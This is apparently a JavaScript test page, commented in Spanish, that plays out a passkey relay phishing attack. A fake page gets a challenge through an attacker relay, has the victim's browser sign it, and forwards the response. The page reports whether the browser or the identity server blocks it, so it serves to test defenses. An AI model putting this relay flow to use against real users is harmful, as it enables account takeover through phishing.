// Passkey pedida desde una página falsa (T19, US-02 ❌5 y ❌6). El challenge lo pide el
// servidor del atacante (PasskeyRelay); el navegador de la víctima lo firma aquí y el
// relay reenvía la respuesta al servidor de identidad.
import { show } from './attack.js';

const button = document.getElementById('passkey-button');
const result = document.getElementById('passkey-result');

button.addEventListener('click', async () => {
  button.disabled = true;
  try {
    await attempt();
  } finally {
    button.disabled = false;
  }
});

async function attempt() {
  const steps = ['1. El servidor del atacante pidió un challenge al servidor de identidad.'];
  const started = await fetch('/relay/options', { method: 'POST' });
  const challenge = await started.json();
  if (!started.ok) {
    show(result, 'error', [challenge.detail ?? 'No se pudo pedir el challenge.']);
    return;
  }

  let credential;
  try {
    credential = await navigator.credentials.get({
      publicKey: PublicKeyCredential.parseRequestOptionsFromJSON(challenge.options),
    });
  } catch (error) {
    // US-02 ❌6: en una IP el navegador corta antes de mostrar la passkey (SecurityError).
    show(result, 'success', [
      ...steps,
      `2. El navegador no ofreció la passkey (${error.name}).`,
      'No hay respuesta firmada que reenviar: el ataque se detuvo en el navegador.',
    ]);
    return;
  }

  // El origin que el navegador puso dentro de lo que firmó: el servidor lo compara con su lista.
  const clientData = JSON.parse(new TextDecoder().decode(credential.response.clientDataJSON));
  steps.push(`2. El navegador firmó. El origin dentro de la respuesta es ${clientData.origin}.`);

  const submitted = await fetch('/relay/submit', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ relayId: challenge.relayId, credential: JSON.stringify(credential) }),
  });
  const answer = await submitted.json();
  if (!submitted.ok) {
    show(result, 'error', [...steps, answer.detail ?? 'No se pudo reenviar la respuesta.']);
    return;
  }

  if (answer.accepted) {
    show(result, 'error', [...steps, `3. ${answer.detail}`, 'El ataque funcionó: el servidor aceptó un origin que no es el suyo.']);
    return;
  }

  show(result, 'success', [
    ...steps,
    `3. ${answer.detail}`,
    'El servidor de identidad rechazó la passkey: el origin no es el suyo.',
  ]);
}
